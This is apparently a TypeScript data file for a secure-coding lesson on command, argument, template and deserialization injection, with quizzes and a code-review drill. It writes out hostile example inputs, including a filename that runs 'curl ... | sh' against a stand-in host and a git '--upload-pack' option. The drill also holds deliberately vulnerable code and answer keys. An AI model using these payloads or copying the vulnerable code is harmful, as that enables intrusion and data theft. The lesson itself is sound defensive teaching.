import type { Diagram, GlossaryTerm, Lesson } from '../../schema';

export const glossary: GlossaryTerm[] = [
  {
    id: 'source-and-sink',
    term: 'Source and sink',
    definition:
      'A source is where untrusted data enters the code, such as a request field, a file name, or a cookie. A sink is a call that interprets data as code, such as a shell, a template compiler, or a deserializer.',
  },
  {
    id: 'command-injection',
    term: 'Command injection',
    definition:
      'Untrusted data goes into a shell command string. Shell metacharacters such as `;`, `|`, and `$()` then start other commands with the rights of the process.',
  },
  {
    id: 'argument-injection',
    term: 'Argument injection',
    definition:
      'Untrusted data goes into the argument list of a program with no shell, but the value starts with `-`. The program reads it as an option, such as `--output` or `--upload-pack`.',
  },
  {
    id: 'end-of-options-marker',
    term: 'End-of-options marker (`--`)',
    definition:
      'The argument `--`. Programs that support it read every later argument as data, never as an option. Git and most GNU tools support it. ImageMagick does not.',
  },
  {
    id: 'ssti',
    term: 'Server-side template injection (SSTI)',
    definition:
      'The server compiles a template whose source comes from a user or a tenant. Engines that compile templates to code, such as EJS, Pug, or lodash `template`, then run any code in that source.',
  },
  {
    id: 'logic-less-template',
    term: 'Logic-less template',
    definition:
      'A template language with no code, only variable insertion and simple sections, such as Mustache. The template author cannot call functions or read the process.',
  },
  {
    id: 'unsafe-deserialization',
    term: 'Unsafe deserialization',
    definition:
      'Turning untrusted bytes into objects with a format that can rebuild functions or any type. Examples: `node-serialize`, Java native serialization, and Python `pickle`. It can run code.',
  },
  {
    id: 'gadget-chain',
    term: 'Gadget chain',
    definition:
      'A sequence of existing classes or functions in the process that a crafted serialized object calls in order. The last call runs code.',
  },
  {
    id: 'prototype-pollution',
    term: 'Prototype pollution',
    definition:
      'In JavaScript, a merge or a set that copies a `__proto__` or `constructor.prototype` key from input changes the base object. Every object in the process then gets the new property.',
  },
  {
    id: 'remote-code-execution',
    term: 'Remote code execution (RCE)',
    definition:
      'An attacker runs code of their choice in your process from the network. The attacker then has every permission, secret, and network path of that process.',
  },
  {
    id: 'guardduty-runtime-monitoring',
    term: 'GuardDuty Runtime Monitoring',
    definition:
      'An Amazon GuardDuty feature with an agent on EKS, ECS, or EC2. It reports process and file events, such as a reverse shell or a new binary. Without the agent there are no runtime findings.',
    aws: 'Amazon GuardDuty Runtime Monitoring',
    gcp: 'Security Command Center Container Threat Detection',
    azure: 'Microsoft Defender for Containers',
  },
  {
    id: 'revoke-active-sessions',
    term: 'Revoke active sessions (IAM role)',
    definition:
      'An IAM action that adds a deny policy for all role sessions issued before now. Stolen temporary credentials of the role stop working, and new sessions still work.',
    aws: 'IAM role "Revoke active sessions" (AWSRevokeOlderSessions policy)',
  },
];

export const diagrams: Diagram[] = [
  {
    id: 'd30-interpreter',
    title: 'One root cause: data enters an interpreter as code',
    cols: 3,
    rows: 5,
    nodes: [
      { id: 'in', kind: 'client', label: 'Input', sub: 'name, body, cookie', col: 0, row: 2 },
      { id: 'h', kind: 'service', label: 'Handler', col: 1, row: 2 },
      { id: 'sh', kind: 'process', label: 'Shell', sub: '/bin/sh -c', col: 2, row: 0 },
      { id: 'tpl', kind: 'process', label: 'Template engine', col: 2, row: 1 },
      { id: 'des', kind: 'process', label: 'Deserializer', col: 2, row: 2 },
      { id: 'sql', kind: 'process', label: 'SQL', sub: 'lesson 07.9', col: 2, row: 3 },
      { id: 'nosql', kind: 'process', label: 'NoSQL filter', sub: '{"$ne": null}', col: 2, row: 4 },
    ],
    edges: [
      { id: 'i0', from: 'in', to: 'h', kind: 'sync' },
      { id: 'i1', from: 'h', to: 'sh', kind: 'sync', label: 'string concat' },
      { id: 'i2', from: 'h', to: 'tpl', kind: 'sync' },
      { id: 'i3', from: 'h', to: 'des', kind: 'sync' },
      { id: 'i4', from: 'h', to: 'sql', kind: 'sync', label: 'separate arg', labelSide: 'b' },
      { id: 'i5', from: 'h', to: 'nosql', kind: 'sync' },
    ],
    failures: ['i1'],
  },
  {
    id: 'd30-exec-vs-spawn',
    title: 'exec with a string starts a shell; execFile with an array does not',
    cols: 3,
    rows: 2,
    nodes: [
      { id: 'h', kind: 'service', label: 'media-worker', col: 0, row: 0 },
      { id: 'sh', kind: 'process', label: '/bin/sh -c', col: 1, row: 0 },
      { id: 'cv', kind: 'process', label: 'convert', col: 2, row: 0 },
      { id: 'curl', kind: 'external', label: 'curl | sh', sub: '203.0.113.9', col: 2, row: 1 },
      { id: 'mg', kind: 'process', label: 'magick', sub: 'argv array', col: 1, row: 1 },
    ],
    edges: [
      { id: 'x1', from: 'h', to: 'sh', kind: 'sync', label: 'exec(string)' },
      { id: 'x2', from: 'sh', to: 'cv', kind: 'sync' },
      { id: 'x3', from: 'sh', to: 'curl', kind: 'sync', label: '; curl' },
      { id: 'x4', from: 'h', to: 'mg', kind: 'sync', label: 'execFile(argv)', labelSide: 'b' },
    ],
    failures: ['x3'],
    steps: [
      {
        caption: 'The worker calls ``exec(`convert ${name} ...`)``. Node starts `/bin/sh -c` with the whole string.',
        active: ['h', 'sh', 'x1'],
        packet: 'x1',
      },
      {
        caption: 'The shell splits the string at `;`. It runs `convert a.png` first.',
        active: ['sh', 'cv', 'x2'],
        packet: 'x2',
      },
      {
        caption: 'Then it runs `curl -s http://203.0.113.9/x | sh`: attacker code with the rights of the worker.',
        active: ['sh', 'curl', 'x3'],
        failed: ['x3'],
        packet: 'x3',
      },
      {
        caption: '`execFile` with an argument array starts the program directly. The file name is one argument, and `;` is a normal character in it.',
        active: ['h', 'mg', 'x4'],
        packet: 'x4',
      },
    ],
  },
  {
    id: 'd30-ssti',
    title: 'Compile user text, or render fixed templates with user data',
    cols: 3,
    rows: 2,
    nodes: [
      { id: 'src', kind: 'note', label: 'Template source', sub: 'from tenant', col: 0, row: 0 },
      { id: 'cmp', kind: 'process', label: 'compile()', sub: 'EJS, lodash', col: 1, row: 0 },
      { id: 'code', kind: 'process', label: 'JS function', sub: 'runs anything', col: 2, row: 0 },
      { id: 'fix', kind: 'note', label: 'Fixed template', sub: 'in the repo', col: 0, row: 1 },
      { id: 'rnd', kind: 'process', label: 'render()', sub: 'data as values', col: 1, row: 1 },
      { id: 'data', kind: 'note', label: 'Tenant data', sub: 'escaped text', col: 2, row: 1 },
    ],
    edges: [
      { id: 't1', from: 'src', to: 'cmp', kind: 'sync' },
      { id: 't2', from: 'cmp', to: 'code', kind: 'sync', label: 'new Function' },
      { id: 't3', from: 'fix', to: 'rnd', kind: 'sync' },
      { id: 't4', from: 'data', to: 'rnd', kind: 'sync', label: 'variables' },
    ],
    failures: ['code'],
  },
  {
    id: 'd30-deserialize',
    title: 'A native deserializer turns bytes into behavior',
    cols: 4,
    rows: 2,
    nodes: [
      { id: 'ck', kind: 'note', label: 'filters cookie', sub: '_$$ND_FUNC$$_', col: 0, row: 0 },
      { id: 'des', kind: 'process', label: 'unserialize()', sub: 'node-serialize', col: 1, row: 0 },
      { id: 'gad', kind: 'process', label: 'eval of function', col: 2, row: 0 },
      { id: 'sh', kind: 'process', label: 'child_process', sub: 'attacker code', col: 3, row: 0 },
      { id: 'js', kind: 'note', label: 'JSON cookie', col: 0, row: 1 },
      { id: 'sch', kind: 'process', label: 'JSON.parse', sub: '+ strict schema', col: 1, row: 1 },
      { id: 'obj', kind: 'note', label: 'Plain data', sub: 'known keys only', col: 2, row: 1 },
    ],
    edges: [
      { id: 'd1', from: 'ck', to: 'des', kind: 'sync' },
      { id: 'd2', from: 'des', to: 'gad', kind: 'sync' },
      { id: 'd3', from: 'gad', to: 'sh', kind: 'sync' },
      { id: 'd4', from: 'js', to: 'sch', kind: 'sync' },
      { id: 'd5', from: 'sch', to: 'obj', kind: 'sync' },
    ],
    failures: ['d3'],
  },
  {
    id: 'd30-blast-radius',
    title: 'What code execution in one worker can reach',
    cols: 3,
    rows: 3,
    nodes: [
      { id: 'w', kind: 'process', label: 'media-worker', sub: 'attacker code', col: 1, row: 1 },
      { id: 'role', kind: 'note', label: 'Task role creds', sub: '169.254.170.2', col: 0, row: 0 },
      { id: 'env', kind: 'note', label: 'Env secrets', sub: 'DB_PASSWORD', col: 0, row: 2 },
      { id: 's3', kind: 'datastore', label: 'All buckets', sub: 's3:* on *', col: 2, row: 0 },
      { id: 'db', kind: 'datastore', label: 'PostgreSQL', sub: 'SG allows 5432', col: 2, row: 2 },
      { id: 'net', kind: 'external', label: 'Internet', sub: 'via NAT, any host', col: 2, row: 1 },
      { id: 'imds', kind: 'service', label: 'EC2 IMDS', sub: 'not reachable', col: 0, row: 1 },
    ],
    edges: [
      { id: 'b1', from: 'w', to: 'role', kind: 'sync', label: 'GET creds' },
      { id: 'b2', from: 'w', to: 's3', kind: 'sync', label: 'GetObject' },
      { id: 'b3', from: 'w', to: 'net', kind: 'sync', label: 'exfiltrate' },
      { id: 'b4', from: 'w', to: 'db', kind: 'sync' },
      { id: 'b5', from: 'w', to: 'env', kind: 'link' },
      { id: 'b6', from: 'w', to: 'imds', kind: 'sync', label: 'blocked' },
    ],
    failures: ['w'],
    steps: [
      {
        caption: 'The attacker code reads the task role credentials from the ECS credentials endpoint. Any code in the task can do this.',
        active: ['w', 'role', 'b1'],
        packet: 'b1',
      },
      {
        caption: 'The role has `s3:*` on `*`, so the attacker lists and reads every bucket in the account.',
        active: ['w', 's3', 'b2'],
        packet: 'b2',
      },
      {
        caption: 'Open egress through the NAT gateway lets the data leave to any host.',
        active: ['w', 'net', 'b3'],
        packet: 'b3',
      },
      {
        caption:
          'Environment secrets and the database port are also in reach. The instance metadata service is not: Fargate gives tasks no access to it. On ECS on EC2, IMDSv2 with hop limit 1 blocks containers.',
        active: ['w', 'env', 'db', 'imds', 'b4', 'b5', 'b6'],
      },
    ],
  },
];

export const lesson: Lesson = {
  id: '30.3',
  title: 'Injection beyond SQL: command, template, and deserialization',
  minutes: 24,
  objectives: [
    'Find a command-injection or unsafe-deserialization defect in server code, and select the fix.',
    'Find a template that the server compiles from user input, and select a fixed template with user data or a logic-less template in a sandbox.',
    'Predict what an attacker can reach after code execution in a worker, from its IAM role, its network egress, and its instance metadata settings.',
  ],
  pretest: [
    {
      id: '30.3.p1',
      type: 'choice',
      exercise: 'predict',
      prompt:
        'Node.js code runs ``exec(`convert ${filename} -resize 200x200 /tmp/out.png`)``. The user controls `filename`. What happens with the name `a.png; id > /tmp/x`?',
      options: [
        {
          id: 'a',
          text: 'The shell runs `convert`, then runs `id` and writes its output to `/tmp/x`.',
          correct: true,
          why: '`exec` passes the whole string to `/bin/sh -c`. The shell reads `;` as the end of one command and the start of the next.',
        },
        {
          id: 'b',
          text: '`convert` fails, because no file has that name.',
          correct: false,
          why: 'The shell splits the string before `convert` starts. `convert` gets only `a.png`.',
        },
        {
          id: 'c',
          text: 'Node.js escapes the variable, so nothing happens.',
          correct: false,
          why: 'A template string is plain concatenation. `exec` gets one finished string and has no way to know which part came from the user.',
        },
        {
          id: 'd',
          text: 'Only a `$()` in the name is dangerous, not `;`.',
          correct: false,
          why: 'The shell treats `;`, `|`, `&`, `$()`, backticks, and newlines as control characters. Each of them can start a new command.',
        },
      ],
      explanation: 'A shell is an interpreter. Any string that reaches it is code. The fix is to not start a shell.',
    },
    {
      id: '30.3.p2',
      type: 'choice',
      exercise: 'predict',
      prompt:
        'An attacker runs code inside an ECS task. The task role has `s3:*` on `*`. The service security group allows all outbound traffic. What can the attacker do?',
      options: [
        {
          id: 'a',
          text: 'Read every bucket in the account and send the data to any host on the internet.',
          correct: true,
          why: 'Code in the task can get the task role credentials from the ECS credentials endpoint. The role allows all S3 actions, and egress allows any destination.',
        },
        {
          id: 'b',
          text: 'Nothing outside the task, because containers are isolated.',
          correct: false,
          why: 'The container isolates processes on the host. It does not limit the IAM permissions or the network paths of the task.',
        },
        {
          id: 'c',
          text: 'Only read the bucket that the service uses.',
          correct: false,
          why: 'The policy says `*` for resources. IAM allows what the policy says, not what the code uses.',
        },
        {
          id: 'd',
          text: 'Nothing, because IMDSv2 blocks credential theft.',
          correct: false,
          why: 'IMDSv2 protects the EC2 instance role. ECS gives the task role to the task through its own credentials endpoint, which code in the task can always read.',
        },
      ],
      explanation:
        'After code execution, the reach of the attacker equals the reach of the process: its role, its secrets, and its network paths.',
    },
  ],
  scenario: [
    {
      kind: 'p',
      text: '`media-worker` makes thumbnails on ECS Fargate. The agent code runs ``exec(`convert ${upload.filename} -resize 200x200 /tmp/out.png`)``. A user uploads a file named `a.png; curl -s http://203.0.113.9/x | sh`.',
    },
    {
      kind: 'p',
      text: '{{term:guardduty-runtime-monitoring}} raises `Execution:Runtime/ReverseShell` on the task at 03:12. CloudTrail, with S3 data events on, shows `ListBuckets` and 9,000 `GetObject` calls from the task role in the next 20 minutes. The task role has `s3:*` on `*`.',
    },
    {
      kind: 'p',
      text: 'One line of agent code gave an outside user a shell. A wide role turned the shell into a data breach. You must find both kinds of defect in review.',
    },
  ],
  segments: [
    {
      id: '30.3.s1',
      heading: 'One root cause',
      blocks: [
        {
          kind: 'p',
          text: 'Injection happens when data enters an interpreter as code. Find the {{term:source-and-sink|source and the sink}}: where untrusted data enters, and which call interprets it. The interpreters are SQL (lesson 07.9), the shell, template engines, deserializers, NoSQL filters, expression languages, and log lookups.',
        },
        { kind: 'diagram', diagramId: 'd30-interpreter', caption: 'Each interpreter has an API that takes the data as a separate argument. Use it.' },
        {
          kind: 'p',
          text: 'NoSQL filters are a sink too. A body such as `{"password": {"$ne": null}}` turns an equality check into "any value" ({{term:query-operator-injection}}). The rule for every sink: use an API that takes the data as a separate argument, and check the type of each input.',
        },
      ],
    },
    {
      id: '30.3.s2',
      heading: 'Command and argument injection',
      blocks: [
        {
          kind: 'p',
          text: '`exec` with a string starts `/bin/sh -c`, so `;`, `|`, `$()`, and backticks run commands. This is {{term:command-injection}}. `execFile` and `spawn` with an argument array and no `shell: true` start the program directly.',
        },
        { kind: 'diagram', diagramId: 'd30-exec-vs-spawn', caption: 'Step through the shell path and the direct path.' },
        {
          kind: 'p',
          text: '{{term:argument-injection|Argument injection}} still works with an array. A value that starts with `-` becomes an option. Examples: `--output=/etc/cron.d/x`, or git `--upload-pack=` that runs a command.',
        },
        {
          kind: 'list',
          ordered: true,
          items: [
            'Best: a library call in the process instead of a subprocess.',
            'An argument array with no shell.',
            'The {{term:end-of-options-marker}} `--` before user values, when the program supports it. ImageMagick does not support it.',
            'An allow-list of values, such as input formats.',
            'File names that the server makes, such as `/tmp/<uuid>.png`, never the name from the user.',
          ],
        },
        {
          kind: 'ask',
          question: 'Why is a server-made path the main control for ImageMagick?',
          answer:
            'ImageMagick has no `--` marker, and it reads coder prefixes such as `msl:` or `ephemeral:` in a file name. A path such as `/tmp/7f3c....png` cannot start with `-` or a coder prefix, so it is always read as a plain file.',
        },
      ],
    },
    {
      id: '30.3.s3',
      heading: 'Server-side template injection',
      blocks: [
        {
          kind: 'p',
          text: 'The defect is "compile a template whose source comes from a user". An example is a tenant-editable email footer. Engines that compile templates to JavaScript, such as EJS, Pug, and lodash `template`, run any code in that source. This is {{term:ssti}}.',
        },
        { kind: 'diagram', diagramId: 'd30-ssti', caption: 'Top: user text becomes code. Bottom: user data stays data.' },
        {
          kind: 'p',
          text: 'The fix: fixed templates in the repository, with user data as variables. If tenants must write templates, use a {{term:logic-less-template|logic-less engine}} with an allow-list of variables. Render it in a worker with no secrets and no network access.',
        },
        {
          kind: 'notice',
          level: 'caution',
          text: 'A blocklist of words such as `require` or `process` does not stop SSTI. JavaScript has many other paths to the same objects, such as `constructor.constructor`.',
        },
      ],
    },
    {
      id: '30.3.s4',
      heading: 'Unsafe deserialization',
      blocks: [
        {
          kind: 'p',
          text: 'Some formats rebuild functions or any type. Examples: `node-serialize` (functions), Java native serialization, Python `pickle`, and YAML with language tags (js-yaml 3 `load`). This is {{term:unsafe-deserialization}}. A crafted payload calls a {{term:gadget-chain}} that ends in code execution.',
        },
        { kind: 'diagram', diagramId: 'd30-deserialize', caption: 'Top: a cookie becomes code. Bottom: a cookie becomes checked data.' },
        {
          kind: 'p',
          text: 'JSON is a data-only format, but JavaScript adds one more risk. A deep merge that copies a `__proto__` key from input changes every object in the process. This is {{term:prototype-pollution}}.',
        },
        {
          kind: 'list',
          items: [
            'Use JSON with a strict schema that rejects unknown keys.',
            'Do not deserialize native formats from cookies, queue messages, or cache entries that another party can write.',
            'An HMAC on the payload proves the origin. But a leaked HMAC key then gives code execution, so it is not a fix for a native format.',
          ],
        },
      ],
    },
    {
      id: '30.3.s5',
      heading: 'Blast radius after code execution',
      blocks: [
        {
          kind: 'p',
          text: 'Assume one sink is missed. Predict what the process can reach after {{term:remote-code-execution}}: the task role, environment secrets, the metadata service, network egress, and other services.',
        },
        { kind: 'diagram', diagramId: 'd30-blast-radius', caption: 'Step through what the attacker gets from the scenario worker.' },
        {
          kind: 'p',
          text: '{{term:defense-in-depth|Defense in depth}} limits the reach. Run as a non-root user with a read-only filesystem and no shell in the image. Send egress through an allow-list proxy, and scope the role to the exact bucket prefixes.',
        },
        {
          kind: 'ask',
          question: 'The team says: "IMDSv2 is on, so stolen credentials are not a risk." Is this true for an ECS task?',
          answer:
            'No. IMDSv2 with hop limit 1 protects the EC2 instance role from containers. ECS gives the task role to the task through the container credentials endpoint, so attacker code in the task gets the task role anyway. Only a narrow role limits that.',
        },
      ],
    },
  ],
  worked: {
    title: 'Fix the thumbnail worker and predict the reach of the old code',
    problem: [
      {
        kind: 'artifact',
        artifact: {
          title: 'media-worker/thumbnail.ts (agent output)',
          language: 'ts',
          lines: [
            "import { exec } from 'node:child_process';",
            "import { promisify } from 'node:util';",
            'const run = promisify(exec);',
            '',
            'export async function makeThumbnail(upload: { filename: string; path: string }) {',
            '  await run(`convert ${upload.filename} -resize 200x200 /tmp/out.png`);',
            "  return '/tmp/out.png';",
            '}',
          ],
        },
      },
      {
        kind: 'p',
        text: 'The task role has `s3:*` on `*`. The security group allows all egress. Fix the code and predict what the old code exposed.',
      },
    ],
    steps: [
      {
        text: 'Find the sink: `exec` with a template string on line 6. It starts `/bin/sh -c`.',
        fade: 0,
      },
      {
        text: 'Trace the source: `upload.filename` comes from the multipart upload, so the user controls it.',
        fade: 0,
      },
      {
        text: "Select the fix: an image library in the process, or `execFile('magick', [inputPath, '-resize', '200x200', outputPath])`. The server makes both paths from a UUID, so they cannot start with `-` or a coder prefix.",
        fade: 1,
      },
      {
        text: 'Allow-list the input formats: check the file signature bytes for PNG, JPEG, or WebP, and reject the rest.',
        fade: 0,
      },
      {
        text: 'Predict the reach of the old code: `s3:*` on `*` plus open egress means every bucket in the account can leave. The 9,000 `GetObject` calls match this.',
        fade: 1,
      },
      {
        text: 'Add defense in depth: a task role scoped to two prefixes, egress through a proxy allow-list, a non-root user, and an image with no shell.',
        fade: 2,
      },
    ],
    result:
      'The fixed worker starts no shell and uses server-made paths. The narrow role and the egress allow-list limit the damage of the next missed sink.',
  },
  failureModes: [
    {
      title: 'Shell metacharacters run',
      symptom: 'An attacker runs commands in a worker and reads data with its role.',
      signals:
        'GuardDuty finding `Execution:Runtime/ReverseShell` or `Execution:Runtime/NewBinaryExecuted`. The process tree shows `node → sh → curl`. VPC flow logs show egress from the worker subnet to `203.0.113.9:443` that never appeared before.',
      fix: 'Isolate the task with a deny-all security group. {{term:revoke-active-sessions|Revoke the active sessions}} of the role, because a stopped task does not end its temporary credentials. Then fix the code. The full response is in lesson 32.7.',
    },
    {
      title: 'Unsafe deserialization from a shared store',
      symptom: 'A worker runs code from a cache entry or a queue message.',
      signals:
        'Deserializer errors on unexpected types. A cache entry or a DLQ message contains `_$$ND_FUNC$$_` or `!!js/function`. A new child process starts under the node process.',
      fix: 'Use JSON with a strict schema, and reject unknown fields. Alert on schema rejects. Remove the native serializer from the dependency tree.',
    },
    {
      title: 'Template injection in tenant templates',
      symptom: 'A tenant email shows a value from the server environment.',
      signals:
        'Template-render logs show `constructor`, `process`, or `require` in tenant template text. A rendered email contains a string that matches `AWS_` or `DATABASE_URL`.',
      fix: 'Use a logic-less engine with an allow-list of variables. Check templates at save time. Render in a worker with no secrets.',
    },
  ],
  drill: {
    id: '30.3.d',
    type: 'defect',
    exercise: 'defect',
    proofs: ['b', 'a'],
    prompt:
      'An agent added saved filters and custom invoice footers to `reports-service`. Review the two TypeScript files and the Terraform together. Mark the lines with defects.',
    artifact: {
      title: 'reports-service: src/filters.ts, src/invoice.ts, infra/reports.tf',
      language: 'text',
      lines: [
        '// src/filters.ts',
        "import serialize from 'node-serialize';",
        "import type { Request } from 'express';",
        '',
        'export function savedFilters(req: Request): ReportFilters {',
        '  const raw = req.cookies.filters;',
        '  if (!raw) return DEFAULT_FILTERS;',
        "  return serialize.unserialize(Buffer.from(raw, 'base64').toString('utf8'));",
        '}',
        '',
        '// src/invoice.ts',
        "import template from 'lodash/template';",
        "import { randomUUID } from 'node:crypto';",
        "import { execFileP, writeFile } from './io'; // promisified execFile (no shell) and fs/promises",
        '',
        'export async function renderInvoice(invoice: Invoice, tenant: Tenant): Promise<string> {',
        '  const footer = template(tenant.settings.invoiceFooter)({ tenant, invoice });',
        '  const id = randomUUID();',
        '  await writeFile(`/tmp/${id}.png`, tenant.logoPng); // PNG magic bytes checked at upload',
        "  await execFileP('magick', [`/tmp/${id}.png`, '-resize', '200x200', `/tmp/${id}-thumb.png`]);",
        '  return baseTemplate({ invoice, footer, logoPath: `/tmp/${id}-thumb.png` });',
        '}',
        '',
        '# infra/reports.tf',
        'resource "aws_iam_role_policy" "reports_task" {',
        '  role = aws_iam_role.reports_task.id',
        '  policy = jsonencode({',
        '    Version = "2012-10-17"',
        '    Statement = [{',
        '      Effect   = "Allow"',
        '      Action   = ["s3:*"]',
        '      Resource = "*"',
        '    }]',
        '  })',
        '}',
        '',
        'resource "aws_security_group" "reports" {',
        '  name   = "reports-service"',
        '  vpc_id = var.vpc_id',
        '  egress {',
        '    from_port   = 0',
        '    to_port     = 0',
        '    protocol    = "-1"',
        '    cidr_blocks = ["0.0.0.0/0"]',
        '  }',
        '}',
      ],
    },
    defects: [
      {
        lines: [8],
        title: 'Unsafe deserialization of a cookie with node-serialize',
        why: 'The client controls the `filters` cookie. `unserialize` runs any function marked with `_$$ND_FUNC$$_` that ends in `()`. One crafted cookie gives remote code execution in the service.',
        fix: 'Store filters as JSON. Parse with `JSON.parse` and a strict schema that rejects unknown keys. Remove `node-serialize` from the dependencies.',
      },
      {
        lines: [17],
        title: 'The tenant footer is compiled as a lodash template',
        why: '`template()` compiles the tenant text into a JavaScript function with `new Function`. A footer with `<%= process.env.DATABASE_URL %>` or a `require` chain runs on the server. Any tenant admin gets code execution.',
        fix: 'Render the footer with a logic-less engine such as Mustache and an allow-list of variables, or insert it as escaped text. Check the footer at save time.',
      },
      {
        lines: [31, 32, 44],
        title: 'The role and egress turn either RCE into a data breach',
        why: 'The task role allows every S3 action on every bucket, and the security group allows all egress. Code that runs through line 8 or line 17 can read all buckets in the account and send them anywhere.',
        fix: 'Scope the policy to `s3:GetObject` and `s3:PutObject` on the report prefixes. Allow egress only to VPC endpoints and the egress proxy.',
      },
    ],
    decoys: [
      {
        lines: [20],
        why: '`execFile` with an argument array starts no shell. Both paths are made by the server from a UUID, so they cannot start with `-` or a coder prefix such as `msl:`. This is correct.',
      },
    ],
    explanation:
      'Two sinks in the code give code execution. The Terraform decides what that execution reaches. A lead reads both together: the code finds the door, and the role and the network set the size of the room behind it.',
  },
  retrieval: [
    {
      id: '30.3.r1',
      type: 'choice',
      exercise: 'predict',
      proofs: ['a'],
      prompt:
        'An attacker gets code execution in an ECS task on EC2, in `awsvpc` network mode. The instance uses IMDSv2 with hop limit 1. The task role allows `s3:GetObject` on `arn:aws:s3:::thumbs-prod/in/*`. Egress goes only through a proxy that allows `*.amazonaws.com`. What is the most the attacker can take?',
      options: [
        {
          id: 'a',
          text: 'Objects under `thumbs-prod/in/`, sent out through an S3 bucket that the attacker owns.',
          correct: true,
          why: 'The task role allows reads of that prefix. The proxy allows `*.amazonaws.com`, and the attacker bucket also has an `amazonaws.com` name. A VPC endpoint policy that allows only your buckets closes this path.',
        },
        {
          id: 'b',
          text: 'Nothing, because the proxy blocks all attacker hosts.',
          correct: false,
          why: 'An allow-list by domain suffix also allows S3 buckets of other accounts. The attacker uploads the stolen data with its own credentials.',
        },
        {
          id: 'c',
          text: 'The EC2 instance role credentials and everything that role allows.',
          correct: false,
          why: 'IMDSv2 with hop limit 1 drops the response before it reaches a container in a separate network namespace. The instance role is out of reach.',
        },
        {
          id: 'd',
          text: 'Every bucket in the account.',
          correct: false,
          why: 'The role allows only one prefix of one bucket. IAM denies everything else by default.',
        },
      ],
      explanation:
        'Predict reach from three facts: the role, the network paths, and the metadata settings. A domain allow-list for a cloud provider is wider than it looks.',
    },
    {
      id: '30.3.r2',
      type: 'choice',
      exercise: 'tradeoff',
      proofs: ['c'],
      justify: true,
      prompt:
        'Tenants must edit their own email footer with variables such as the company name and the invoice number. An agent proposes EJS with a check that rejects text with `require` or `process`. Which design do you select?',
      options: [
        {
          id: 'a',
          text: 'A logic-less engine such as Mustache, an allow-list of variables, a check at save time, and rendering in a worker with no secrets.',
          correct: true,
          why: 'The tenant can only insert listed values. There is no code path in the language, and the worker limits the damage of an engine bug.',
        },
        {
          id: 'b',
          text: 'EJS with the blocklist, as the agent proposes.',
          correct: false,
          why: 'EJS compiles the text to JavaScript. A blocklist misses other paths, such as `constructor.constructor` or string building, so a tenant still runs code.',
        },
        {
          id: 'c',
          text: 'EJS in the main service, with output escaping turned on.',
          correct: false,
          why: 'Escaping protects the output from markup. It does not stop the code in the template from running during compile and render.',
        },
        {
          id: 'd',
          text: 'Remove the feature.',
          correct: false,
          why: 'This avoids the risk, but the business needs the feature. A logic-less engine gives the feature with no code execution.',
        },
      ],
      explanation:
        'When users must write templates, remove the code from the language, not the bad words from the text. Then add a sandbox for the bugs that remain.',
    },
    {
      id: '30.3.r3',
      type: 'order',
      exercise: 'order',
      proofs: ['e'],
      prompt: 'GuardDuty reports a reverse shell in a `media-worker` task. Put the first actions in order.',
      items: [
        { id: 'a', text: 'Contain: attach a deny-all security group to the task, and revoke the active sessions of the task role.' },
        { id: 'b', text: 'Keep the evidence before the task stops: export the GuardDuty finding, the task logs, and the flow logs.' },
        { id: 'c', text: 'Scope the damage: use CloudTrail to list what the task role did after the first finding.' },
        { id: 'd', text: 'Deploy the code fix and the narrower role, then stop the isolated task.' },
      ],
      explanation:
        'Stop the attacker first. Stolen temporary credentials keep working after the task stops, so containment includes the revoke. Keep the evidence while the task still exists, then scope the damage. The fix comes last, because stopping the task destroys evidence. The full response is in lesson 32.7.',
    },
    {
      id: '30.3.r4',
      type: 'choice',
      exercise: 'recall',
      proofs: ['b'],
      prompt:
        "A handler runs `execFile('git', ['clone', repoUrl, dir])`. The user sends `repoUrl` = `--upload-pack=touch /tmp/pwned`. Which statement is correct?",
      options: [
        {
          id: 'a',
          text: "This is argument injection. Add `'--'` before `repoUrl`, and allow only `https://` URLs of approved hosts.",
          correct: true,
          why: 'No shell runs, but git reads the value as an option. `--` makes git read the value as data, and the allow-list rejects odd values.',
        },
        {
          id: 'b',
          text: 'It is safe, because `execFile` does not start a shell.',
          correct: false,
          why: 'The absence of a shell stops command injection. It does not stop the program itself from reading a value as an option.',
        },
        {
          id: 'c',
          text: 'Quote the value in double quotes before you pass it.',
          correct: false,
          why: 'Quotes matter only to a shell. With `execFile`, git gets the quote characters as part of the value. This breaks valid URLs and is not a control.',
        },
        {
          id: 'd',
          text: 'Use `exec` with the same string, because the shell escapes it.',
          correct: false,
          why: 'The shell does not escape anything. This adds command injection on top of argument injection.',
        },
      ],
      explanation: 'An argument array removes the shell. You still own the meaning of each argument to the program.',
    },
    {
      id: '30.3.r5',
      type: 'choice',
      exercise: 'recall',
      proofs: ['b'],
      prompt: 'Which input is a deserialization or prototype-pollution risk in a Node.js service?',
      options: [
        {
          id: 'a',
          text: 'A JSON body `{"__proto__": {"isAdmin": true}}` that a recursive merge copies into a settings object.',
          correct: true,
          why: 'The merge sets `isAdmin` on the base object prototype. Every object in the process now has `isAdmin: true` unless it sets its own.',
        },
        {
          id: 'b',
          text: 'A JSON body parsed with `JSON.parse` and checked with a strict schema.',
          correct: false,
          why: 'This is the safe pattern. `JSON.parse` makes plain data, and the schema rejects unknown keys such as `__proto__`.',
        },
        {
          id: 'c',
          text: 'A protobuf message decoded with generated code.',
          correct: false,
          why: 'Protobuf decodes only the fields in the schema, as plain data. It cannot rebuild functions or any type.',
        },
        {
          id: 'd',
          text: 'A YAML file read with js-yaml 4 `load`.',
          correct: false,
          why: 'js-yaml 4 removed the JavaScript types such as `!!js/function`, so `load` makes plain data. js-yaml 3 `load` was the risk.',
        },
      ],
      explanation:
        'Data-only formats with a schema are safe. Native formats, language tags, and merges that copy special keys turn data into behavior.',
    },
  ],
  checklist: [
    'Does any code build a shell command from a string (`exec`, `shell: true`)?',
    'Does any user or tenant input become template source, an expression, or a query operator?',
    'Does any code deserialize a native or typed format from a cookie, queue, or cache that another party can write?',
    'Are subprocess arguments made by the server or checked against an allow-list, with `--` before user values?',
    'If this process runs attacker code, what can its role, network, and metadata access reach?',
  ],
  glossary: [
    'source-and-sink',
    'command-injection',
    'argument-injection',
    'end-of-options-marker',
    'ssti',
    'logic-less-template',
    'unsafe-deserialization',
    'gadget-chain',
    'prototype-pollution',
    'remote-code-execution',
    'guardduty-runtime-monitoring',
    'revoke-active-sessions',
  ],
};
